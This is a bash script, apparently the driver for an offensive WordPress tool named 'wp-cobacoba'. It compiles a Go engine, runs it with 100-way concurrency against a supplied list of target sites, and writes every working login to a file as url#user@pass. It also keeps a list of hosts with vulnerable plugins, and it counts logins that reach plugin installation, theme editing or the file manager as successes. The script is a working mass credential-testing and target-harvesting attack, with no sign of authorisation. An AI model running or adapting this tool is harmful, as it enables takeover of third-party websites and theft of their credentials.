#!/usr/bin/env bash
# Sweep a target list through the engine.
#   bash scripts/sweep.sh "/path/to/list.txt" [concurrency]
# Writes:
#   out/sweep.json  full results
#   out/works.txt   url#user@pass for every login that worked
#   out/vuln.txt    hosts with a vulnerable plugin
set -euo pipefail
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
BIN="$ROOT/bin/wp-cobacoba"
[ -x "$BIN" ] || (cd "$ROOT/engine" && go build -ldflags="-s -w" -o "$BIN" .)

LIST="${1:?usage: sweep.sh <list.txt> [concurrency]}"
CONC="${2:-100}"
OUT="$ROOT/out"
mkdir -p "$OUT"

echo ">> $LIST  (concurrency $CONC)"
time "$BIN" -mode check -f "$LIST" -c "$CONC" -timeout 8 -json > "$OUT/sweep.json"

python3 - "$OUT" <<'PY'
import json, sys, os
out = sys.argv[1]
rows = json.load(open(os.path.join(out, "sweep.json")))["results"]
works, vuln = [], []
good = {"success","woocommerce","wp_file_manager","plugin_install","theme_editor","add_page","add_post"}
for r in rows:
    if r["status"] in good:
        works.append(f'{r["url"]}#{r["username"]}@{r["password"]}' if r.get("username") else r["url"])
    if r["status"] == "cve_vulnerable":
        cves = ",".join(c["cve"] for c in r.get("cves", []) if c["status"] == "vulnerable")
        vuln.append(f'{r["url"].split("/")[2]}  {cves}')
open(os.path.join(out, "works.txt"), "w").write("\n".join(works) + "\n")
open(os.path.join(out, "vuln.txt"), "w").write("\n".join(vuln) + "\n")
from collections import Counter
print(f"   {len(rows)} checked — {len(works)} works, {len(vuln)} vuln")
print("   " + str(dict(Counter(r["status"] for r in rows))))
PY
echo ">> wrote $OUT/works.txt and $OUT/vuln.txt"
